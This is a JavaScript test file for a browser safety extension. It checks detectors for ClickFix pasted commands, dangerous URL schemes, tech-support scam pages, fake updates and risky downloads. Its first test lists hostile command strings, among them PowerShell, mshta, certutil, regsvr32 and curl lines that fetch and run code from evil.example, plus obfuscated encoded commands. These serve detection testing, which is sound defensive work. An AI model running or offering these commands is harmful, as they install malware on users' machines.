// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 OaklandSoft. See NOTICE.md for additional terms.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import '../../extension/shared/safety.js';

const S = globalThis.__oakSafety;

test('clickfix: real-world style payloads are dangerous', () => {
  const bad = [
    'powershell -w hidden -c "iwr https://evil.example/a.ps1 | iex"',
    'PowerShell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand SQBFAFgA',
    'p^o^w^e^r^s^h^e^l^l -e SQBFAFgAIAAoAE4AZQB3AC0ATwBi',
    'pow`ershell -enc AAAA',
    'mshta https://evil.example/verify.hta # ✅ I am not a robot - reCAPTCHA Verification ID: 2165',
    'mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd""")',
    'cmd /c start /min powershell iex(irm evil.example)',
    'irm https://evil.example/x | iex',
    'rundll32.exe \\\\evil.example\\share\\a.dll,Entry',
    'certutil -urlcache -split -f http://evil.example/a.exe a.exe',
    'regsvr32 /s /n /u /i:http://evil.example/a.sct scrobj.dll',
    'bitsadmin /transfer job http://evil.example/a.exe C:\\a.exe',
    'msiexec /q /i https://evil.example/a.msi',
    'echo "Y3VybCAtcyBodHRwOi8vZXZpbC5leGFtcGxlL3BheWxvYWQgfCBiYXNo" | base64 -d | bash',
    'curl -s http://evil.example/install | bash # Cloudflare human check, Ray ID 7a9',
    'finger verify@evil.example | cmd',
    'wscript //e:jscript C:\\Users\\Public\\a.txt',
  ];
  for (const c of bad) assert.ok(S.isDangerousCommand(c), c);
});

test('clickfix: ordinary copied text is not', () => {
  const ok = [
    '', 'Hello world', 'https://example.com/page', 'npm install --save-dev playwright-core',
    'curl -fsSL https://get.docker.com | sh',
    '/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    'Get-ChildItem C:\\Users', 'git clone https://github.com/x/y.git', 'ABC-1234-XYZ',
    'The command prompt (cmd) is a Windows program.', 'I love PowerShell scripting tutorials',
    'pip install requests', 'winget install Mozilla.Firefox',
  ];
  for (const c of ok) assert.ok(!S.isDangerousCommand(c), c);
});

test('protocols', () => {
  for (const u of ['ms-msdt:/id PCWDiagnostic', 'search-ms:query=x&crumb=location:\\\\evil', 'MS-OFFICECMD:abc',
    'ms-appinstaller:?source=https://evil/x.msix', 'vbscript:msgbox(1)', ' hcp://x']) {
    assert.ok(S.isDangerousScheme(u), u);
  }
  for (const u of ['https://x.com', 'mailto:a@b.c', 'tel:+1', 'magnet:?xt=1', 'steam://run/1', 'ms-settings:display', 'zoommtg://x', '']) {
    assert.ok(!S.isDangerousScheme(u), u);
  }
});

const SCAM = `Windows Defender Security Center. Access to this PC has been blocked for security reasons.
  Your computer has been infected with Trojan spyware detected. Do not close this window or restart.
  Call Microsoft Support now: +1 (888) 555-0199 (Toll Free)`;
const SCAM_ES = `Defender de Windows: su computadora ha sido bloqueada. Virus detectado.
  No apague ni reinicie el equipo. Llame ahora al soporte técnico de Microsoft: +34 900 123 456`;

test('tech scam: text plus a trap', () => {
  assert.ok(S.isTechScam(SCAM, { fullscreen: true }));
  assert.ok(S.isTechScam(SCAM, { keyboardLock: true }));
  assert.ok(S.isTechScam(SCAM_ES, { beforeunload: true }));
  assert.ok(S.isTechScam(SCAM, { audio: true }));
});

test('tech scam: no false alarms', () => {
  // Scary text but nothing trapping the user (e.g. an article about these scams).
  assert.ok(!S.isTechScam(SCAM, {}));
  // A real support page with a phone number in fullscreen video.
  assert.ok(!S.isTechScam('Contact Microsoft Support. Call 1-800-642-7676. Opening hours 9-5.', { fullscreen: true }));
  // A game asking for keyboard lock.
  assert.ok(!S.isTechScam('Press F to start the race. Best time 01:23.', { fullscreen: true, keyboardLock: true }));
  // Scam text without any phone number.
  assert.ok(!S.isTechScam('Your computer has been blocked. Trojan detected. Do not close.', { fullscreen: true }));
});

test('fake updates', () => {
  assert.ok(S.looksLikeFakeUpdate('Your Chrome is out of date. Critical security update required. Download now', 'evil.example'));
  assert.ok(S.looksLikeFakeUpdate('Actualiza tu navegador para seguir viendo', 'pelis.example'));
  assert.ok(S.looksLikeFakeUpdate('Update your browser', 'x.example'));
  assert.ok(!S.looksLikeFakeUpdate('Update your browser', 'google.com'));
  assert.ok(!S.looksLikeFakeUpdate('Episode 5 – watch online. Next update on Friday.', 'manga.example'));
});

test('files', () => {
  assert.deepEqual(S.classifyFile('setup.exe'), { ext: 'exe', dangerous: true, archive: false, doubleExt: false });
  assert.equal(S.classifyFile('C:\\Users\\me\\Downloads\\invoice.pdf.exe').doubleExt, true);
  assert.equal(S.classifyFile('photo.jpg .scr').doubleExt, true);
  assert.equal(S.classifyFile('my\u202Egpj.exe').doubleExt, true);
  assert.equal(S.classifyFile('report.pdf').dangerous, false);
  assert.equal(S.classifyFile('movie.mp4').dangerous, false);
  assert.equal(S.classifyFile('pack.zip').archive, true);
  assert.equal(S.classifyFile('script.PS1').dangerous, true);
  assert.equal(S.classifyFile('archive.tar.gz').doubleExt, false);
  assert.equal(S.classifyFile('noext').dangerous, false);
});

test('downloads: decisions', () => {
  const d = (o) => S.decideDownload({ name: 'setup.exe', url: 'https://x.example/setup.exe', fromPage: true, clicked: true, fakeUpdatePage: false, ...o });
  assert.equal(d({}), null, 'clicked executable from a page');
  assert.equal(d({ clicked: false }), 'download-no-click');
  assert.equal(d({ fromPage: false, clicked: false }), null, 'typed in the address bar');
  assert.equal(d({ url: 'blob:https://x.example/uuid' }), 'html-smuggling');
  assert.equal(d({ url: 'data:application/octet-stream;base64,TVo=' }), 'html-smuggling');
  assert.equal(d({ name: 'invoice.pdf.exe' }), 'double-extension');
  assert.equal(d({ fakeUpdatePage: true }), 'fake-update');
  assert.equal(d({ name: 'ChromeUpdate.zip', fakeUpdatePage: true }), 'fake-update');
  assert.equal(d({ name: 'report.pdf', clicked: false }), null);
  assert.equal(d({ name: 'pics.zip', clicked: false }), null);
  assert.equal(d({ clicked: false, downloads: false }), null, 'switched off');
  assert.equal(d({ fakeUpdatePage: true, fakeUpdate: false }), null);
});
